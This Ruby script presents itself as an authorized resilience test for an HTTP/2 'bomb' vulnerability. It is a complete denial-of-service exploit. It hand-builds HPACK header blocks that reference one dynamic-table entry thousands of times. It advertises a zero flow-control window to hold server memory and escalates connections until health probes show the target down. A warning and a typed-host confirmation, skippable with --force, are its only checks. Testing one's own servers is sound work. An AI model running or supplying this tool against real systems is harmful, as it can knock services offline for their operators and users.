#!/usr/bin/env ruby
# frozen_string_literal: true
#
# http2_bomb_test.rb
# Resilience test for CVE-2026-49975 ("HTTP/2 Bomb") — AUTHORIZED SELF-TEST ONLY.
#
# Reproduces the two-phase technique in a *controlled, escalating* way:
#   1) HPACK "bookkeeping" bomb: insert one entry into the HPACK dynamic table,
#      then reference it thousands of times via 1-byte indexed representations,
#      forcing the server to materialize a huge header list from a tiny payload.
#   2) Flow-control Slowloris hold: advertise SETTINGS_INITIAL_WINDOW_SIZE = 0 and
#      never send WINDOW_UPDATE, so the server cannot flush responses and the
#      allocated memory stays pinned while connections are held open.
#
# It ESCALATES gradually and runs a health probe between steps; it stops the moment
# the site stops answering (that is your "it went down" signal) or when limits/errors
# from the server show it is patched/protected.
#
# Run ONLY against infrastructure you own or are explicitly authorized to test.
#
# Usage:
#   ruby http2_bomb_test.rb --host example.com [options]
#
require 'socket'
require 'openssl'
require 'optparse'
require 'uri'

# ---------------------------------------------------------------------------
# Options
# ---------------------------------------------------------------------------
opts = {
  host: nil,
  port: 443,
  sni: nil,
  probe_path: '/',
  refs: 20_000,        # indexed references per stream (the amplification core)
  streams: 10,         # streams opened per connection
  conns_start: 1,      # connections in the first step
  conns_max: 40,       # hard ceiling on concurrent connections
  conns_step: 2,       # +N connections each escalation step
  step_wait: 2.0,      # seconds to let memory settle before probing
  probe_timeout: 6.0,  # seconds; probe slower than this counts as degraded
  fail_threshold: 2,   # consecutive failed/degraded probes => "it's down", stop
  hold: true,          # zero-window hold (keep connections + memory pinned)
  force: false,        # skip the interactive ownership confirmation
}

OptionParser.new do |o|
  o.banner = 'Usage: ruby http2_bomb_test.rb --host HOST [options]'
  o.on('--host HOST')            { |v| opts[:host] = v }
  o.on('--port PORT', Integer)   { |v| opts[:port] = v }
  o.on('--sni NAME')             { |v| opts[:sni] = v }
  o.on('--probe-path PATH')      { |v| opts[:probe_path] = v }
  o.on('--refs N', Integer)      { |v| opts[:refs] = v }
  o.on('--streams N', Integer)   { |v| opts[:streams] = v }
  o.on('--conns-start N', Integer) { |v| opts[:conns_start] = v }
  o.on('--conns-max N', Integer) { |v| opts[:conns_max] = v }
  o.on('--conns-step N', Integer) { |v| opts[:conns_step] = v }
  o.on('--step-wait SEC', Float) { |v| opts[:step_wait] = v }
  o.on('--probe-timeout SEC', Float) { |v| opts[:probe_timeout] = v }
  o.on('--no-hold')              { opts[:hold] = false }
  o.on('--force')                { opts[:force] = true }
end.parse!

abort 'ERROR: --host is required' unless opts[:host]
opts[:sni] ||= opts[:host]

# ---------------------------------------------------------------------------
# Safety confirmation
# ---------------------------------------------------------------------------
unless opts[:force]
  warn "\e[33m"
  warn '  HTTP/2 Bomb resilience test (CVE-2026-49975)'
  warn "  Target: #{opts[:host]}:#{opts[:port]}"
  warn '  This can cause real downtime. Run ONLY on systems you own/are authorized to test.'
  warn "\e[0m"
  print "  Type the host name to confirm (#{opts[:host]}): "
  $stdout.flush
  answer = $stdin.gets&.strip
  abort 'Aborted: confirmation did not match.' unless answer == opts[:host]
end

# ---------------------------------------------------------------------------
# HTTP/2 frame + minimal HPACK helpers
# ---------------------------------------------------------------------------
PREFACE = "PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"

# Frame types
T_DATA = 0x0; T_HEADERS = 0x1; T_RST = 0x3; T_SETTINGS = 0x4
T_PING = 0x6; T_GOAWAY = 0x7; T_WINDOW = 0x8; T_CONTINUATION = 0x9
# Flags
F_ACK = 0x1; F_END_STREAM = 0x1; F_END_HEADERS = 0x4
# Settings ids
S_INITIAL_WINDOW = 0x4

def frame(type, flags, sid, payload)
  len = payload.bytesize
  [(len >> 16) & 0xFF, (len >> 8) & 0xFF, len & 0xFF, type, flags].pack('C5') +
    [sid & 0x7FFFFFFF].pack('N') + payload
end

# Build the bomb header block for one request stream.
def bomb_header_block(authority, refs)
  b = +''.b
  b << "\x82".b                                  # :method GET (static idx 2)
  b << "\x87".b                                  # :scheme https (static idx 7)
  b << "\x84".b                                  # :path / (static idx 4)
  b << "\x41".b << [authority.bytesize].pack('C') << authority.b  # :authority literal (name idx 1)
  # Insert one near-empty entry into the dynamic table -> becomes dynamic index 62.
  b << "\x40".b << [1].pack('C') << 'x'.b << [0].pack('C')        # ("x","")
  # Reference it `refs` times via a 1-byte indexed representation (0x80 | 62 = 0xBE).
  b << ("\xBE".b * refs)
  b
end

# A small, valid request block for the health probe (no bomb).
def probe_header_block(authority, path)
  b = +''.b
  b << "\x82".b                                  # :method GET
  b << "\x87".b                                  # :scheme https
  if path == '/'
    b << "\x84".b
  else
    b << "\x04".b << [path.bytesize].pack('C') << path.b   # :path literal (name idx 4, no index)
  end
  b << "\x41".b << [authority.bytesize].pack('C') << authority.b  # :authority
  b
end

# Send a header block as HEADERS (+ CONTINUATION) split by max frame size.
def send_headers(io, sid, block, end_stream:, max_frame: 16_384)
  chunks = block.bytes.each_slice(max_frame).map { |s| s.pack('C*') }
  chunks = [''.b] if chunks.empty?
  chunks.each_with_index do |chunk, i|
    last = (i == chunks.length - 1)
    if i.zero?
      flags = 0
      flags |= F_END_STREAM if end_stream
      flags |= F_END_HEADERS if last
      io.write frame(T_HEADERS, flags, sid, chunk)
    else
      flags = last ? F_END_HEADERS : 0
      io.write frame(T_CONTINUATION, flags, sid, chunk)
    end
  end
end

# Open a TLS+h2 connection; returns the SSLSocket or raises.
def open_h2(host, port, sni, initial_window: nil, connect_timeout: 8.0)
  raw = Socket.tcp(host, port, connect_timeout: connect_timeout)
  ctx = OpenSSL::SSL::SSLContext.new
  ctx.alpn_protocols = ['h2']
  ctx.verify_mode = OpenSSL::SSL::VERIFY_NONE   # self-test: don't fail on cert issues
  ssl = OpenSSL::SSL::SSLSocket.new(raw, ctx)
  ssl.hostname = sni
  ssl.sync_close = true
  ssl.connect
  unless ssl.alpn_protocol == 'h2'
    ssl.close
    raise "ALPN did not negotiate h2 (got #{ssl.alpn_protocol.inspect}) — server is not serving HTTP/2 here"
  end
  ssl.write(PREFACE)
  settings = +''.b
  settings << [S_INITIAL_WINDOW, initial_window].pack('nN') if initial_window
  ssl.write frame(T_SETTINGS, 0, 0, settings)
  ssl
end

# Iterate decoded HTTP/2 frames until `deadline`; yields (type, flags, sid, payload).
# `break` from the block stops early (returns from the method).
def each_frame(io, deadline)
  buf = +''.b
  loop do
    while buf.bytesize >= 9
      len = (buf.getbyte(0) << 16) | (buf.getbyte(1) << 8) | buf.getbyte(2)
      break if buf.bytesize < 9 + len
      type    = buf.getbyte(3)
      flags   = buf.getbyte(4)
      sid     = buf.byteslice(5, 4).unpack1('N') & 0x7FFFFFFF
      payload = buf.byteslice(9, len)
      buf = buf.byteslice(9 + len, buf.bytesize) || ''.b
      yield type, flags, sid, payload
    end
    rem = deadline - monotonic
    return if rem <= 0
    ready = IO.select([io], nil, nil, rem)
    return unless ready
    begin
      buf << io.read_nonblock(65_536)
    rescue IO::WaitReadable
      next
    rescue EOFError, IOError, OpenSSL::SSL::SSLError
      return
    end
  end
end

# Read the server's initial SETTINGS and ACK it (proper handshake).
# Returns any rejection signals (GOAWAY/RST) seen in the short window.
def handshake(io, budget: 1.5)
  saw = { goaway: false, rst: false }
  acked = false
  each_frame(io, monotonic + budget) do |type, flags, _sid, payload|
    case type
    when T_SETTINGS
      if (flags & F_ACK).zero?
        io.write frame(T_SETTINGS, F_ACK, 0, ''.b)
        acked = true
      end
    when T_PING
      io.write frame(T_PING, F_ACK, 0, payload) if (flags & F_ACK).zero?
    when T_GOAWAY then saw[:goaway] = true
    when T_RST    then saw[:rst] = true
    end
    break if acked
  end
  saw
end

def monotonic
  Process.clock_gettime(Process::CLOCK_MONOTONIC)
end

# ---------------------------------------------------------------------------
# Health probe: separate connection, normal window, time to first HEADERS.
# Returns :ok / :degraded / :down with latency.
# ---------------------------------------------------------------------------
def health_probe(opts)
  t0 = monotonic
  io = open_h2(opts[:host], opts[:port], opts[:sni], connect_timeout: opts[:probe_timeout])
  handshake(io, budget: 1.0)
  send_headers(io, 1, probe_header_block(opts[:sni], opts[:probe_path]), end_stream: true)
  got = false
  each_frame(io, t0 + opts[:probe_timeout]) do |type, _flags, sid, _payload|
    if type == T_HEADERS && sid == 1
      got = true
      break
    end
  end
  latency = monotonic - t0
  io.close rescue nil
  if !got
    [:down, latency]
  elsif latency > (opts[:probe_timeout] * 0.5)
    [:degraded, latency]
  else
    [:ok, latency]
  end
rescue => e
  [:down, (monotonic - (t0 || monotonic)), e.message]
end

# ---------------------------------------------------------------------------
# One bomb connection: open, fire `streams` bomb streams, keep it open (held).
# ---------------------------------------------------------------------------
def fire_bomb_connection(opts)
  iw = opts[:hold] ? 0 : nil
  io = open_h2(opts[:host], opts[:port], opts[:sni], initial_window: iw)
  sig = handshake(io)
  block = bomb_header_block(opts[:sni], opts[:refs])
  sid = 1
  opts[:streams].times do
    send_headers(io, sid, block, end_stream: false)
    sid += 2
  end
  # brief look for server pushback (RST/GOAWAY => header-count limits enforced)
  each_frame(io, monotonic + 0.4) do |type, _f, _s, _p|
    sig[:goaway] = true if type == T_GOAWAY
    sig[:rst]    = true if type == T_RST
  end
  { io: io, signals: sig }
rescue => e
  { io: nil, error: e.message }
end

# ---------------------------------------------------------------------------
# Main escalation loop
# ---------------------------------------------------------------------------
puts "=== HTTP/2 Bomb resilience test ==="
puts "target        : #{opts[:host]}:#{opts[:port]} (sni=#{opts[:sni]})"
puts "refs/stream   : #{opts[:refs]}   streams/conn: #{opts[:streams]}   hold: #{opts[:hold]}"
puts "escalation    : #{opts[:conns_start]} -> #{opts[:conns_max]} conns, step +#{opts[:conns_step]}"
puts

# Baseline reachability / h2 check
print 'baseline probe... '
state, lat, err = health_probe(opts)
if state == :down
  puts "FAILED (#{err || 'no response'})."
  puts 'If this is an ALPN/h2 error, the endpoint does not serve HTTP/2 => not exposed to this CVE.'
  exit 1
end
puts format('OK (%.2fs)', lat)

held = []         # kept-open bomb connections
fails = 0
peak_conns = 0
verdict = :survived

trap('INT') do
  puts "\n[interrupted] tearing down #{held.size} connections..."
  held.each { |h| h[:io]&.close rescue nil }
  exit 130
end

conns_this_step = opts[:conns_start]
total_conns = 0

catch(:done) do
  loop do
    # add a batch of bomb connections
    rejected = 0
    conns_this_step.times do
      break if total_conns >= opts[:conns_max]
      r = fire_bomb_connection(opts)
      if r[:io]
        held << r
        total_conns += 1
        rejected += 1 if r[:signals] && (r[:signals][:goaway] || r[:signals][:rst])
      else
        rejected += 1
      end
    end
    peak_conns = [peak_conns, total_conns].max

    if rejected.positive?
      puts "[info] server returned GOAWAY/RST on #{rejected} connection(s) — header/limit enforcement active (good sign of patching)."
    end

    # let it settle, then probe
    sleep opts[:step_wait]
    state, lat, err = health_probe(opts)
    msg = format('[step] held=%-3d conns -> probe %-8s (%.2fs)%s',
                 total_conns, state.to_s, lat, err ? " #{err}" : '')
    puts msg

    if state == :down || state == :degraded
      fails += 1
      if fails >= opts[:fail_threshold]
        verdict = (state == :down ? :down : :degraded)
        throw :done
      end
    else
      fails = 0
    end

    if total_conns >= opts[:conns_max]
      verdict = :survived
      throw :done
    end

    conns_this_step = opts[:conns_step]
  end
end

puts
puts '=== RESULT ==='
case verdict
when :down
  puts "\e[31mVULNERABLE: site stopped responding at ~#{peak_conns} held connections "\
       "(#{peak_conns * opts[:streams]} bomb streams, #{opts[:refs]} refs each).\e[0m"
  puts 'The HTTP/2 frontend exhausted resources under the bookkeeping+hold chain.'
when :degraded
  puts "\e[33mAT RISK: responses degraded badly at ~#{peak_conns} held connections.\e[0m"
  puts 'Not fully down, but latency blew past half the probe timeout — would likely fall under more load.'
else
  puts "\e[32mHELD UP: site stayed responsive through #{peak_conns} held connections "\
       "(#{peak_conns * opts[:streams]} bomb streams).\e[0m"
  puts 'Either the frontend is patched (header-count limits / table caps) or a WAF/edge dropped the payloads.'
end

puts "\ntearing down #{held.size} connections..."
held.each { |h| h[:io]&.close rescue nil }
puts 'done.'
